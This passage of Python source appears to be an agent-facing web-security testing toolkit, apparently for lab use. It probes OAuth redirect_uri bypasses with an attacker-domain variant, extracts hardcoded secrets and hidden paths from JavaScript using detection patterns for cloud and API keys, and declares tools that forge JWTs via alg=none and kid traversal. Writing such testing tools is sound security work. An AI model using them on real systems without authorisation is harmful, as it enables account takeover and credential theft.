    elif is_redirect:
        reason = f"{code} 有跳转但 Location={_short(loc, 120)!r} 不含 {EVIL_DOMAIN}：跳转被收束到合法回调"
    elif code in (400, 401, 403):
        reason = f"{code}：redirect_uri 被服务端拒绝（严格校验）"
    else:
        reason = f"{code} 无跳转且响应不含 {EVIL_DOMAIN}：改写值未被采信"
    return {"variant": variant, "status": code, "location": _short(loc, 300),
            "accepted": accepted, "reason": reason}


def classify_redirect_strictness(probes: list[dict]) -> dict:
    by_variant = {str(p.get("variant")): p for p in probes or [] if p.get("variant")}
    prefix_names = ("suffix", "userinfo_at", "path_traversal")
    prefix_hits = [name for name in prefix_names if by_variant.get(name, {}).get("accepted")]
    subdomain_hit = bool(by_variant.get("subdomain_prefix", {}).get("accepted"))
    full_hit = bool(by_variant.get("full_replace", {}).get("accepted"))
    hits = [name for name in ("suffix", "userinfo_at", "path_traversal",
                              "subdomain_prefix", "full_replace")
            if by_variant.get(name, {}).get("accepted")]
    baseline = by_variant.get("original", {})
    baseline_ok = bool(baseline.get("accepted"))
    if full_hit:
        verdict = "open"
        reason = ("完全替换 host 的变体也被采信：等于完全不做 redirect_uri 校验（开放重定向 → code 外泄 → 账号接管）"
                  + (f"，同时 {', '.join(hits)} 全部通过" if len(hits) > 1 else ""))
    elif subdomain_hit and not prefix_hits:
        verdict = "wildcard"
        reason = ("只有子域前缀变体被采信：白名单形如 *.example.com 的通配，"
                  "任一子域（含可注册/被接管的子域）都能收授权码")
    elif hits:
        verdict = "prefix_bypass"
        reason = (f"仅前缀/子串类变体被采信（{', '.join(hits)}）：白名单是字符串前缀或子串匹配，"
                  "在合法回调后追加攻击域即可绕过")
    elif baseline_ok:
        verdict = "strict"
        reason = "原值跳转成功而改写变体全部被拒：redirect_uri 精确校验，未见绕过"
    else:
        verdict = "strict"
        reason = ("原值也未产生有效跳转、改写变体全部被拒：未观察到绕过"
                  "（也可能是 client_id/回调未注册，需换已注册回调复测）")
    return {"verdict": verdict, "reason": reason,
            "accepted_variants": hits, "baseline_accepted": baseline_ok}


def analyze_authorize_params(params: dict) -> list[dict]:
    """authorize 请求的静态检查（state/PKCE/response_type/scope）。"""
    params = params if isinstance(params, dict) else {}
    checks: list[dict] = []
    state = str(params.get("state") or "").strip()
    checks.append({
        "check": "state", "present": bool(state), "risky": not state,
        "verdict": "confirmed" if not state else "refuted",
        "reason": ("authorize 请求没有 state：回调无法与用户会话绑定，可做 CSRF/授权码注入"
                   if not state else
                   f"存在 state（{_short(state, 16)}）：仍需确认回调端真正比对，仅存在不等于校验"),
    })
    challenge = str(params.get("code_challenge") or "").strip()
    method = str(params.get("code_challenge_method") or "").strip().upper()
    if not challenge:
        checks.append({
            "check": "pkce", "present": False, "risky": True, "verdict": "confirmed",
            "reason": "没有 code_challenge：无 PKCE，授权码一旦被拦截（重定向/日志/Referer）即可直接兑换",
        })
    elif method == "PLAIN":
        checks.append({
            "check": "pkce", "present": True, "risky": True, "verdict": "confirmed",
            "reason": "code_challenge_method=plain：PKCE 降级，challenge 即 verifier，拦截后可直接兑换",
        })
    else:
        checks.append({
            "check": "pkce", "present": True, "risky": False, "verdict": "refuted",
            "reason": f"存在 code_challenge（method={method or '未声明，按 S256 假定'}）：PKCE 生效",
        })
    response_type = str(params.get("response_type") or "").strip().lower()
    if "token" in response_type or "id_token" in response_type:
        checks.append({
            "check": "response_type", "present": True, "risky": True, "verdict": "confirmed",
            "reason": f"response_type={response_type}：隐式流把 token 放在 fragment 里，"
                      "前端 JS/历史记录可直接读到",
        })
    else:
        checks.append({
            "check": "response_type", "present": bool(response_type), "risky": False,
            "verdict": "refuted" if response_type else "unknown",
            "reason": (f"response_type={response_type}：授权码流，token 不直接暴露给前端"
                       if response_type else "没有 response_type 参数：流程类型未知，需看服务端默认值"),
        })
    scope = str(params.get("scope") or "")
    wide = bool(re.search(r"(^|\s)(admin|write|manage|all|\*)(\s|$)", scope, re.I))
    checks.append({
        "check": "scope", "present": bool(scope), "risky": wide,
        "verdict": "confirmed" if wide else "refuted",
        "reason": (f"scope={_short(scope, 80)} 含高权 scope：拿到 code 即拿到管理面权限"
                   if wide else f"scope={_short(scope, 80) or '(未声明)'}：未见高权 scope 关键字"),
    })
    return checks


async def oauth_flow_map(args: dict, user_id: int = 0, task_id: str = "") -> dict:
    raw_url = str(args.get("authorize_url") or "").strip()
    if not raw_url:
        return {"ok": False, "error": "authorize_url required",
                "reason": "缺少 authorize_url，无法映射 OAuth 流程"}
    authorize_url = raw_url if "://" in raw_url else "http://" + raw_url
    parts = urlsplit(authorize_url)
    if not parts.netloc:
        return {"ok": False, "error": "invalid authorize_url",
                "reason": f"authorize_url 缺少 host：{_short(raw_url, 120)}"}
    params = dict(parse_qsl(parts.query, keep_blank_values=True))
    redirect_uri = str(args.get("redirect_uri") or params.get("redirect_uri") or "").strip()
    client_id = str(args.get("client_id") or params.get("client_id") or "").strip()
    if client_id:
        params["client_id"] = client_id
        authorize_url = _with_param(authorize_url, "client_id", client_id)
    if redirect_uri:
        params["redirect_uri"] = redirect_uri
        authorize_url = _with_param(authorize_url, "redirect_uri", redirect_uri)

    checks = analyze_authorize_params(params)
    headers = _headers(args.get("headers"))
    probes: list[dict] = []
    for variant in build_redirect_variants(redirect_uri):
        probe_url = _with_param(authorize_url, "redirect_uri", variant["url"])
        try:
            resp = await _request("GET", probe_url, headers=headers, follow=False)
        except (ValueError, PermissionError, httpx.HTTPError) as exc:
            probes.append({"variant": variant["variant"], "url": _short(variant["url"], 200),
                           "status": 0, "location": "", "accepted": False,
                           "reason": f"探测未完成（{type(exc).__name__}: {_short(exc)}）"})
            continue
        judged = judge_redirect(variant["variant"], resp.status_code,
                                resp.headers.get("location", ""),
                                original_uri=redirect_uri)
        judged["url"] = _short(variant["url"], 200)
        probes.append(judged)

    strictness = (classify_redirect_strictness(probes) if probes else
                  {"verdict": "unknown",
                   "reason": "未提供 redirect_uri，无法派生变体探测 redirect 严格性",
                   "accepted_variants": [], "baseline_accepted": False})
    checks.append({
        "check": "redirect_uri", "present": bool(redirect_uri),
        "risky": strictness["verdict"] in ("prefix_bypass", "open", "wildcard"),
        "verdict": strictness["verdict"], "reason": strictness["reason"],
    })

    risk_level = {"wildcard": "critical", "open": "critical", "prefix_bypass": "high"}.get(
        strictness["verdict"], "low")
    if risk_level == "low" and any(c.get("risky") for c in checks):
        risk_level = "medium"
    risky = [c for c in checks if c.get("risky")]
    reasons = [f"authorize 参数 {len(params)} 个（{', '.join(list(params)[:6]) or '无'}）"]
    reasons.append(f"redirect 严格性={strictness['verdict']}：{strictness['reason']}")
    if risky:
        reasons.append("风险项：" + "；".join(f"{c['check']}={c['verdict']}（{c['reason']}）"
                                            for c in risky))
    else:
        reasons.append("state/PKCE/response_type/scope 均未发现缺失项")
    return {
        "ok": True,
        "authorize_url": _short(authorize_url, 400),
        "params": params,
        "client_id": client_id,
        "redirect_uri": redirect_uri,
        "checks": checks,
        "probes": probes,
        "verdict": strictness["verdict"],
        "risk_level": risk_level,
        "reason": "；".join(reasons),
    }


# ---------------------------------------------------------------------------
# JS 端点/密钥提取
# ---------------------------------------------------------------------------

ENDPOINT_KEYWORDS = ("api", "graphql", "rest", "internal", "admin", "debug", "auth",
                     "oauth", "upload", "login", "v1/", "v2/", "v3/", "/v1", "/v2", "/v3")
HIDDEN_RE = re.compile(
    r"/(admin|internal|debug|private|manage|management|console|actuator|swagger|"
    r"metrics|backup|staging|test|dev|hidden|secret)(/|$|\?|\.)", re.I)
QUERY_PAIR_RE = re.compile(r"[?&]([A-Za-z_][A-Za-z0-9_]{0,30})=")
STRING_RE = re.compile(r"""["'`]([^"'`\r\n]{2,300})["'`]""")
BODY_BLOCK_RE = re.compile(
    r"(?:params|data|body|payload|query|form)\s*[:=]\s*\{([^{}]{0,600})\}", re.I)
BODY_KEY_RE = re.compile(r"([A-Za-z_][A-Za-z0-9_]{0,40})\s*:")

SECRET_PATTERNS = (
    ("aws_access_key", re.compile(r"\b(AKIA[0-9A-Z]{16})\b")),
    ("github_token", re.compile(r"\b(gh[pousr]_[A-Za-z0-9]{36,255})\b")),
    ("openai_key", re.compile(r"\b(sk-[A-Za-z0-9][A-Za-z0-9\-_]{14,80})")),
    ("google_api_key", re.compile(r"\b(AIza[0-9A-Za-z_\-]{35})\b")),
    ("slack_token", re.compile(r"\b(xox[abprs]-[A-Za-z0-9\-]{10,})\b")),
    ("jwt", re.compile(r"\b(eyJ[A-Za-z0-9_\-]{8,}\.[A-Za-z0-9_\-]{8,}\.[A-Za-z0-9_\-]{0,})")),
    ("private_key", re.compile(r"(-----BEGIN [A-Z ]{0,20}PRIVATE KEY-----)")),
    ("generic_secret", re.compile(
        r"""(?i)\b(?:api[_-]?key|apikey|secret|client[_-]?secret|access[_-]?token|"""
        r"""password|passwd|auth[_-]?token|private[_-]?key)\b["']?\s*[:=]\s*["']([^"'\s]{8,120})["']""")),
)


def _mask(value: str) -> str:
    text = str(value or "")
    if len(text) <= 8:
        return text[:2] + "***"
    return f"{text[:4]}***{text[-4:]}"


def extract_js_artifacts(content: str) -> dict:
    """从 JS 文本里抽端点/参数/密钥候选/隐藏路径（纯函数）。"""
    text = content or ""
    endpoints: list[str] = []
    seen_endpoints: set[str] = set()
    params: list[str] = []
    seen_params: set[str] = set()
    hidden: list[str] = []
    seen_hidden: set[str] = set()

    def add_param(name: str) -> None:
        if name and name not in seen_params:
            seen_params.add(name)
            params.append(name)

    for match in STRING_RE.finditer(text):
        literal = match.group(1).strip()
        if len(literal) < 3:
            continue
        low = literal.lower()
        if not (literal.startswith("/") or literal.startswith("http://")
                or literal.startswith("https://")):
            continue
        if HIDDEN_RE.search(low) and literal not in seen_hidden:
            seen_hidden.add(literal)
            hidden.append(literal)
        looks_like_endpoint = (
            any(key in low for key in ENDPOINT_KEYWORDS)
            or bool(re.search(r"/v\d+/", low))
            or ("?" in literal and "=" in literal and "/" in literal)
        )
        if looks_like_endpoint and literal not in seen_endpoints:
            seen_endpoints.add(literal)
            endpoints.append(literal)
        for pair in QUERY_PAIR_RE.finditer(literal):
            add_param(pair.group(1))

    for block in BODY_BLOCK_RE.finditer(text):
        for key in BODY_KEY_RE.finditer(block.group(1)):
            add_param(key.group(1))

    secrets: list[dict] = []
    seen_secrets: set[tuple[str, str]] = set()
    for rule, pattern in SECRET_PATTERNS:
        for match in pattern.finditer(text):
            value = match.group(1)
            key = (rule, value)
            if key in seen_secrets:
                continue
            seen_secrets.add(key)
            secrets.append({"rule": rule, "match": value, "preview": _mask(value),
                            "offset": match.start()})
    secrets.sort(key=lambda item: item["offset"])

    return {
        "bytes": len(text),
        "endpoints": endpoints[:MAX_LIST],
        "params": params[:MAX_LIST],
        "secrets": secrets[:40],
        "hidden_paths": hidden[:60],
    }


async def js_api_extract(args: dict, user_id: int = 0, task_id: str = "") -> dict:
    """唯一的 JS 抽取实现（1B / NEW-07 合并）。

    入参：url | js_text（兼容旧名 content）；mode = urls | apis | both（默认 both）。
    出参统一带 urls / endpoints / params / secrets / hidden_paths，按 mode 裁剪载荷。
    js_extract_apis 已降级为别名，内部转发到这里（见该 handler）。
    """
    content = args.get("js_text")
    if not (isinstance(content, str) and content.strip()):
        content = args.get("content")
    url = str(args.get("url") or "").strip()
    mode = str(args.get("mode") or "both").strip().lower()
    if mode not in ("urls", "apis", "both"):
        mode = "both"
    source = ""
    truncated = False
    status = 0
    text = ""
    if isinstance(content, str) and content.strip():
        text = content[:MAX_JS_BYTES]
        truncated = len(content) > MAX_JS_BYTES
        source = "content"
    elif url:
        try:
            resp = await _request("GET", url, headers=_headers(args.get("headers")),
                                  timeout=JS_TIMEOUT, follow=True)
        except (ValueError, PermissionError, httpx.HTTPError) as exc:
            return {"ok": False, "error": f"{type(exc).__name__}: {_short(exc)}",
                    "reason": f"JS 抓取失败（{type(exc).__name__}），无法提取端点"}
        status = resp.status_code
        truncated = len(resp.content) > MAX_JS_BYTES
        text = resp.content[:MAX_JS_BYTES].decode("utf-8", errors="replace")
        source = "url"
    else:
        # 正常路径由 schema.anyOf 拦住（见 js_api_extract 的 schema）；这里是直调兜底。
        return {"ok": False, "error": "invalid_args",
                "hint": '必填 url 或 js_text 之一；示例 {"url": "http://TARGET/app.js"} 或 '
                        '{"js_text": "(function(){fetch(\'/api/v1/orders/1\')})()"}',
                "reason": "既没有 url 也没有 js_text：需要目标 JS 地址或 JS 正文"}

    artifacts = extract_js_artifacts(text)
    if not text.strip():
        return {"ok": False, "error": "empty js body", "source": source, "status": status,
                "reason": f"JS 正文为空（HTTP {status}），没有可提取的字符串字面量"}

    rules = sorted({item["rule"] for item in artifacts["secrets"]})
    counts: dict[str, int] = {}
    for item in artifacts["secrets"]:
        counts[item["rule"]] = counts.get(item["rule"], 0) + 1
    decoy_rules = sorted(rule for rule, count in counts.items() if count > 1)
    reasons = [f"从 {artifacts['bytes']} 字节 JS 提取 {len(artifacts['endpoints'])} 个端点、"
               f"{len(artifacts['params'])} 个参数名、{len(artifacts['secrets'])} 个密钥候选、"
               f"{len(artifacts['hidden_paths'])} 条隐藏路径"]
    if rules:
        reasons.append(f"密钥规则命中：{', '.join(rules)}（高置信前缀，AWS/GitHub/OpenAI/GCP/JWT 形态）")
    if decoy_rules:
        reasons.append(f"{', '.join(decoy_rules)} 有多个候选，很可能是真 token + 诱饵并存："
                       "需逐个带到隐藏接口实测，不要只取第一个")
    if artifacts["hidden_paths"]:
        reasons.append(f"隐藏路径示例：{', '.join(artifacts['hidden_paths'][:3])}")
    if truncated:
        reasons.append(f"正文超过 {MAX_JS_BYTES} 字节已截断，长尾端点可能漏")
    if not artifacts["endpoints"]:
        reasons.append("未命中 /api 类字面量：可能是打包混淆/动态拼接，需换 sourcemap 或爬 XHR")
    payload = {
        "ok": True,
        "mode": mode,
        "source": source,
        "status": status,
        "truncated": truncated,
        "bytes": artifacts["bytes"],
        "endpoints": artifacts["endpoints"],
        "urls": _js_absolute_urls(text),
        "params": artifacts["params"],
        "secrets": artifacts["secrets"],
        "hidden_paths": artifacts["hidden_paths"],
        "risk_level": "high" if artifacts["secrets"] else (
            "medium" if artifacts["hidden_paths"] else "low"),
        "reason": "；".join(reasons),
    }
    if mode == "urls":
        payload["endpoints"] = []
        payload["params"] = []
    elif mode == "apis":
        payload["urls"] = []
    return payload


def _js_absolute_urls(text: str, limit: int = 200) -> list[str]:
    """mode=urls 用：抽 JS 里的绝对地址（http/https），去重保序。"""
    out: list[str] = []
    for match in STRING_RE.finditer(text or ""):
        literal = match.group(1).strip()
        if not (literal.startswith("http://") or literal.startswith("https://")):
            continue
        if literal not in out:
            out.append(literal)
        if len(out) >= limit:
            break
    return out


# ---------------------------------------------------------------------------
# 导出：schema + handlers
# ---------------------------------------------------------------------------

AUTHZ_TOOL_SCHEMAS = [
    {"type": "function", "function": {
        "name": "graphql_schema_dump",
        "description": (
            "Send a standard GraphQL introspection query (POST JSON) and judge whether "
            "introspection is enabled; parse types/queries/mutations, flag dangerous "
            "mutations (delete/update/role/flag/token). When disabled, retry "
            '{__type(name:"Query"){name fields{name}}} as a half-blind probe. '
            "Always returns a reason."
        ),
        "parameters": {"type": "object", "properties": {
            "url": {"type": "string", "description": "GraphQL endpoint URL (POST target)"},
            "headers": {"type": "object", "additionalProperties": {"type": "string"},
                        "description": "Extra request headers (Authorization/Cookie/...)"},
            "variant": {"type": "string", "enum": ["a", "b"],
                        "description": "Lab variant selector appended as ?variant="},
        }, "required": ["url"]}}},
    {"type": "function", "function": {
        "name": "jwt_inspect",
        "description": (
            "Decode JWT header/payload and judge alg_none / kid_traversal / weak_hmac "
            "(20-40 common HMAC secrets) plus claim risks (exp/aud/iss/role/jku). "
            "Each verdict is confirmed|refuted|unknown with a reason."
        ),
        "parameters": {"type": "object", "properties": {
            "token": {"type": "string", "description": "Raw JWT (Bearer prefix tolerated)"},
        }, "required": ["token"]}}},
    {"type": "function", "function": {
        "name": "jwt_forge",
        "description": (
            "Forge a JWT: alg=none (strip signature), HS256/384/512 re-sign with a known "
            "secret, kid injection (e.g. ../../dev/null) and claim overrides. Explains why "
            "the forged token is acceptable."
        ),
        "parameters": {"type": "object", "properties": {
            "token": {"type": "string", "description": "Base token to derive from (optional)"},
            "claims": {"type": "object", "description": "Claims to merge/override"},
            "alg": {"type": "string", "enum": ["none", "HS256", "HS384", "HS512"]},
            "secret": {"type": "string", "description": "HMAC secret (empty string = empty key)"},
            "kid": {"type": "string", "description": "header.kid value, e.g. ../../dev/null"},
        }, "required": []}}},
    {"type": "function", "function": {
        "name": "oauth_flow_map",
        "description": (
            "Parse an OAuth authorize URL, then probe redirect_uri variants (suffix, "
            "userinfo@, ../, subdomain prefix, full replace) with redirects disabled and "
            "classify strictness as strict|prefix_bypass|wildcard|open. Also reports "
            "missing state/PKCE. Always returns a reason."
        ),
        "parameters": {"type": "object", "properties": {
            "authorize_url": {"type": "string", "description": "Full /authorize URL with query"},
            "redirect_uri": {"type": "string", "description": "Override redirect_uri"},
            "client_id": {"type": "string", "description": "Override client_id"},
        }, "required": ["authorize_url"]}}},
    {"type": "function", "function": {
        "name": "js_api_extract",
        "description": (
            "Extract URLs, API endpoints, parameter names, hardcoded secret candidates "
            "(AKIA/ghp_/sk-/AIza/JWT) and hidden paths (admin/internal/debug) from JS, "
            "either fetched from a URL (20s timeout, 500KB cap) or passed as js_text. "
            "At least one of url/js_text is required. mode=urls returns absolute URLs only, "
            "mode=apis returns endpoints/params only, mode=both (default) returns everything. "
            "This is the single implementation; js_extract_apis is a deprecated alias."
        ),
        "parameters": {"type": "object", "properties": {
            "url": {"type": "string", "description": "JS URL to fetch"},
            "js_text": {"type": "string", "description": "Raw JS text (takes precedence over url)"},
            "content": {"type": "string", "description": "Legacy alias of js_text"},
            "mode": {"type": "string", "enum": ["urls", "apis", "both"],
                     "description": "What to return (default both)"},
        },
            "required": [],
            "anyOf": [{"required": ["url"]}, {"required": ["js_text"]}, {"required": ["content"]}]}}},
]

AUTHZ_HANDLERS = {
    "graphql_schema_dump": graphql_schema_dump,
    "jwt_inspect": jwt_inspect,
    "jwt_forge": jwt_forge,
    "oauth_flow_map": oauth_flow_map,
    "js_api_extract": js_api_extract,
}
